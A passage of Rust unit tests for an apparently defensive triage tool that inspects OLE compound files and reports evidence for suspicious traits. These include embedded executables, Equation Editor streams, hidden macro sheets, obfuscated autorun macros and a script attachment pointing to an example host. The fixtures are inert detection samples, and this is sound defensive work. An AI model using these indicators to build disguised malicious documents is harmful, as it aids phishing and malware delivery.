        assert_eq!(header, &stream[..stream.len() - pe.len()]);
        assert!(header.ends_with(&(pe.len() as u32).to_le_bytes()));
        assert_eq!(
            place(&file, evidence, "embedded file in stream \u{1}Ole10Native"),
            pe
        );
    }

    /// Swap the second and third sectors of a stream's chain, in the file
    /// and in the FAT: the stream reads the same, but its sectors no
    /// longer follow one another.
    fn scatter(file: &mut [u8], path: &str) {
        let first = Cfb::parse(file).unwrap().stream(path).unwrap().start as usize;
        let fat = (u32_at(file, 0x4c).unwrap() as usize + 1) * 512;
        let (second, third) = (first + 1, first + 2);
        let (low, high) = file.split_at_mut((third + 1) * 512);
        low[(second + 1) * 512..].swap_with_slice(&mut high[..512]);
        let after = u32_at(file, fat + third * 4).unwrap();
        for (sector, next) in [
            (first, third as u32),
            (third, second as u32),
            (second, after),
        ] {
            file[fat + sector * 4..][..4].copy_from_slice(&next.to_le_bytes());
        }
    }

    #[test]
    fn a_stream_in_scattered_sectors_is_shown_as_its_content_not_at_a_file_offset() {
        let payload: Vec<u8> = (0..6000u32).map(|i| (i % 249) as u8).collect();
        let stream = package("notes.txt", &payload);
        let mut file = CfbBuilder::default()
            .stream("\u{1}Ole10Native", &stream)
            .build();
        scatter(&mut file, "\u{1}Ole10Native");
        let cfb = Cfb::parse(&file).unwrap();
        assert_eq!(
            cfb.read(cfb.stream("\u{1}Ole10Native").unwrap(), MAX_ITEM),
            stream
        );
        let findings = found(&file);
        let evidence = evidence_of(&findings, "ole-package");
        // The header is inside the first sector: it has a place in the file.
        let start = stream.len() - payload.len();
        assert_eq!(
            place(
                &file,
                evidence,
                "label, paths and size of the embedded file in stream \u{1}Ole10Native",
            ),
            &stream[..start]
        );
        // The embedded file runs over the sectors that were swapped: it is
        // shown as the stream's content, at its offset in the stream.
        assert_eq!(evidence.spots.len(), 2, "{evidence:#?}");
        assert_eq!(evidence.matches.len(), 1, "{evidence:#?}");
        let shown = &evidence.matches[0];
        assert_eq!(shown.part, "embedded file");
        assert_eq!(
            shown.place,
            Place::Inner {
                label: "stream \u{1}Ole10Native".to_string(),
                offset: Some(start as u64),
            }
        );
        assert_eq!(shown.len, payload.len());
        assert_eq!(shown.bytes, &payload[..shown.bytes.len()]);
        assert!(shown.read && !shown.bytes.is_empty());
    }

    #[test]
    fn a_class_identifier_is_shown_where_it_is_stored() {
        let mut ole_stream = vec![1, 0, 0, 2];
        ole_stream.extend_from_slice(&NOTABLE_CLASSES[1].0);
        let mut file = CfbBuilder::default()
            .stream("\u{1}Ole", &ole_stream)
            .stream("Equation Native", &[0x1c, 0, 0, 0, 2, 0])
            .stream("EncryptedPackage", &[0u8; 64])
            .build();
        // The root entry's own class: the packager.
        let root = Cfb::parse(&file).unwrap().entries[0].at.unwrap();
        file[root + 0x50..root + 0x60].copy_from_slice(&NOTABLE_CLASSES[6].0);
        let findings = found(&file);
        let of = |start: &str| {
            findings
                .iter()
                .find(|f| f.description.starts_with(start))
                .and_then(|f| f.evidence.as_deref())
                .unwrap_or_else(|| panic!("no evidence for {start} in {findings:#?}"))
        };
        // In a stream's content: a matched pattern, not a field.
        let link = of("OLE link object");
        assert_eq!(link.spots.len(), 1);
        let spot = &link.spots[0];
        assert_eq!((spot.part.as_str(), spot.len), ("class identifier", 16));
        assert!(!spot.read);
        assert_eq!(file[spot.offset..spot.offset + 16], NOTABLE_CLASSES[1].0);
        // In a directory entry: the field is named.
        let packager = of("Packager object");
        let spot = &packager.spots[0];
        assert_eq!(spot.part, "CLSID of directory entry 0 (Root Entry)");
        assert_eq!(spot.offset, root + 0x50);
        assert_eq!(file[spot.offset..spot.offset + 16], NOTABLE_CLASSES[6].0);
        // Told by a stream's name alone: the stream's directory entry.
        assert!(is_entry_of(
            place(
                &file,
                of("Equation Editor"),
                "directory entry 2 (Equation Native)"
            ),
            "Equation Native"
        ));
        assert!(is_entry_of(
            place(
                &file,
                evidence_of(&findings, "office-encrypted"),
                "directory entry 3 (EncryptedPackage)"
            ),
            "EncryptedPackage"
        ));

        // Data from another check: that check says where the identifier is.
        let (mut pool, mut out) = (Pool::new(), Out::default());
        check_classes(&ole_stream, &mut Cx::new(&mut pool, &mut out, true));
        assert_eq!(out.findings.len(), 1);
        assert!(out.findings[0].evidence.is_none());
    }

    #[test]
    fn a_macro_sheet_shows_its_record_and_an_encrypted_workbook_its_own() {
        let filepass = record(0x002f, &[1, 0, 1, 0, 1, 0]);
        let hidden = boundsheet("Macro1", 1, 2);
        let mut workbook = record(0x0809, &[0, 6, 5, 0, 0, 0, 0, 0]);
        workbook.extend(&filepass);
        workbook.extend(boundsheet("Sheet1", 0, 0));
        workbook.extend(&hidden);
        workbook.extend(record(0x000a, &[]));
        let file = CfbBuilder::default().stream("Workbook", &workbook).build();
        let findings = found(&file);
        let evidence = evidence_of(&findings, "office-encrypted");
        assert_eq!(
            place(&file, evidence, "FILEPASS record in stream Workbook"),
            filepass
        );
        assert!(is_entry_of(
            place(&file, evidence, "directory entry 1 (Workbook)"),
            "Workbook"
        ));
        let evidence = evidence_of(&findings, "office-xlm");
        assert_eq!(
            facts(evidence),
            [(
                Fact::Read,
                "BOUNDSHEET record: sheet type (dt) 0x01, where 0x01 is a macro sheet; hidden state (hsState) 2, where 0 is visible"
            )]
        );
        let shown = place(&file, evidence, "BOUNDSHEET record in stream Workbook");
        assert_eq!(shown, hidden);
        assert_eq!((shown[8], shown[9]), (2, 1));
        assert!(shown.ends_with(b"Macro1"));
        assert!(is_entry_of(
            place(&file, evidence, "directory entry 1 (Workbook)"),
            "Workbook"
        ));
    }

    #[test]
    fn a_message_attachment_shows_its_data_and_its_name() {
        let name = utf16("statement.js");
        let script = b"var u = 'http://files.example.test/next';";
        let file = CfbBuilder::default()
            .stream("__substg1.0_0037001F", b"S\0u\0b\0")
            .stream("__attach_version1.0_#00000000/__substg1.0_3707001F", &name)
            .stream("__attach_version1.0_#00000000/__substg1.0_37010102", script)
            .build();
        let findings = found(&file);
        let evidence = evidence_of(&findings, "mail-attachment");
        assert_eq!(
            facts(evidence),
            [(
                Fact::Read,
                "Stream Size 41 in the directory entry of the attachment's data; 41 bytes of it read"
            )]
        );
        assert!(is_entry_of(
            place(
                &file,
                evidence,
                "directory entry 4 (__attach_version1.0_#00000000/__substg1.0_37010102)"
            ),
            "__substg1.0_37010102"
        ));
        assert_eq!(
            place(
                &file,
                evidence,
                "attachment name in stream __attach_version1.0_#00000000/__substg1.0_3707001F"
            ),
            name
        );
        assert_eq!(
            place(
                &file,
                evidence,
                "attachment data in stream __attach_version1.0_#00000000/__substg1.0_37010102"
            ),
            script
        );

        // With no name stream, the evidence says which were looked for.
        let file = CfbBuilder::default()
            .stream("__attach_version1.0_#00000000/__substg1.0_37010102", script)
            .build();
        let findings = found(&file);
        let evidence = evidence_of(&findings, "mail-attachment");
        assert_eq!(
            evidence.facts[1],
            (
                Fact::Read,
                "no stream holds the attachment's name (__substg1.0_3707001F or __substg1.0_3704001F in the same storage)"
                    .to_string()
            )
        );
    }

    #[test]
    fn the_summary_and_a_damaged_file_show_the_header_that_was_read() {
        let file = CfbBuilder::default()
            .stream("WordDocument", &[0u8; 5000])
            .stream("Data", b"some bytes")
            .build();
        let findings = found(&file);
        let evidence = evidence_of(&findings, "ole-info");
        assert_eq!(
            facts(evidence),
            [
                (
                    Fact::Measured,
                    "2 stream(s) reached from the root entry, in a directory of 4 entries (at most 16384 are read)"
                ),
                (Fact::Read, "Word document: told by the stream WordDocument"),
            ]
        );
        let header = place(&file, evidence, "compound file header");
        assert_eq!(header.len(), 512);
        assert_eq!(header[..8], MAGIC);
        assert!(is_entry_of(
            place(&file, evidence, "directory entry 1 (WordDocument)"),
            "WordDocument"
        ));

        // A sector size the format does not have: nothing past the header
        // is read.
        let mut damaged = file.clone();
        damaged[0x1e] = 10;
        let findings = found(&damaged);
        let evidence = evidence_of(&findings, "ole-damaged");
        assert_eq!(
            facts(evidence),
            [(
                Fact::Read,
                &*format!(
                    "header fields: Sector Shift 10 (9 and 12 are read), Number of FAT Sectors 1, First Directory Sector Location 0; the content is {} bytes long",
                    damaged.len()
                )
            )]
        );
        assert_eq!(
            place(&damaged, evidence, "compound file header")[..8],
            MAGIC
        );
    }

    #[test]
    fn inside_another_file_every_place_is_an_offset_in_that_content() {
        // A compound file found inside the file under triage, as a VBA
        // project is inside a newer Office document: its offsets are not
        // offsets of the file, and are not given as such.
        let inner = CfbBuilder::default()
            .stream("VBA/ThisDocument", &module_stream(MACRO))
            .build();
        let (mut pool, mut out) = (Pool::new(), Out::default());
        let mut cx = Cx::new(&mut pool, &mut out, true);
        cx.depth = 1;
        check(&inner, &mut cx);
        assert!(out.findings.len() >= 5, "{:#?}", out.findings);
        for finding in &out.findings {
            let evidence = finding.evidence.as_deref().unwrap();
            assert!(evidence.spots.is_empty(), "{finding:#?}");
            assert!(!evidence.matches.is_empty(), "{finding:#?}");
        }
        let evidence = evidence_of(&out.findings, "macro-autorun");
        let entry = evidence
            .matches
            .iter()
            .find(|m| m.part == "directory entry 2 (VBA/ThisDocument)")
            .unwrap();
        let Place::Inner {
            label,
            offset: Some(offset),
        } = &entry.place
        else {
            panic!("{entry:#?}");
        };
        assert_eq!(label, INNER);
        assert_eq!(entry.len, 128);
        assert_eq!(inner[*offset as usize..][..entry.bytes.len()], entry.bytes);
        assert!(entry.bytes.starts_with(&utf16("ThisDocument")));
    }

    #[test]
    fn every_finding_says_what_it_rests_on_and_every_place_is_in_the_file() {
        let pe = PeBuilder::default().build();
        let mut workbook = record(0x002f, &[1, 0, 1, 0, 1, 0]);
        workbook.extend(boundsheet("Macro1", 1, 2));
        let mut source = String::from(MACRO);
        source.push_str(&"x = Chr(65) & StrReverse(y)\r\n".repeat(30));
        let mut ole_stream = vec![1, 0, 0, 2];
        ole_stream.extend_from_slice(&NOTABLE_CLASSES[1].0);
        let files = [
            CfbBuilder::default()
                .stream("WordDocument", &[0u8; 5000])
                .stream("Macros/VBA/ThisDocument", &module_stream(&source))
                .stream("\u{1}Ole10Native", &package("a.exe", &pe))
                .stream("\u{1}Ole", &ole_stream)
                .stream("Equation Native", &[0x1c, 0, 0, 0, 2, 0])
                .stream("EncryptedPackage", &[0u8; 64])
                .build(),
            CfbBuilder::default().stream("Workbook", &workbook).build(),
            CfbBuilder::default()
                .stream("__attach_version1.0_#00000000/__substg1.0_37010102", &pe)
                .build(),
            CfbBuilder::default().build()[..600].to_vec(),
        ];
        let mut categories = std::collections::BTreeSet::new();
        for file in &files {
            for finding in found(file) {
                // Findings of the embedded files are another check's.
                if finding.source != "check:ole" {
                    continue;
                }
                categories.insert(finding.category.clone());
                let evidence = finding
                    .evidence
                    .as_deref()
                    .unwrap_or_else(|| panic!("no evidence: {finding:#?}"));
                assert!(
                    !evidence.spots.is_empty() || !evidence.matches.is_empty(),
                    "{finding:#?}"
                );
                for spot in &evidence.spots {
                    assert!(
                        spot.len > 0 && spot.offset + spot.len <= file.len(),
                        "{spot:?}"
                    );
                }
            }
        }
        assert_eq!(
            categories.into_iter().collect::<Vec<_>>(),
            [
                "macro-autorun",
                "macro-download",
                "macro-exec",
                "macro-memory",
                "macro-obfuscation",
                "mail-attachment",
                "office-encrypted",
                "office-macro",
                "office-xlm",
                "ole-class",
                "ole-damaged",
                "ole-info",
                "ole-package",
            ]
        );
    }
}
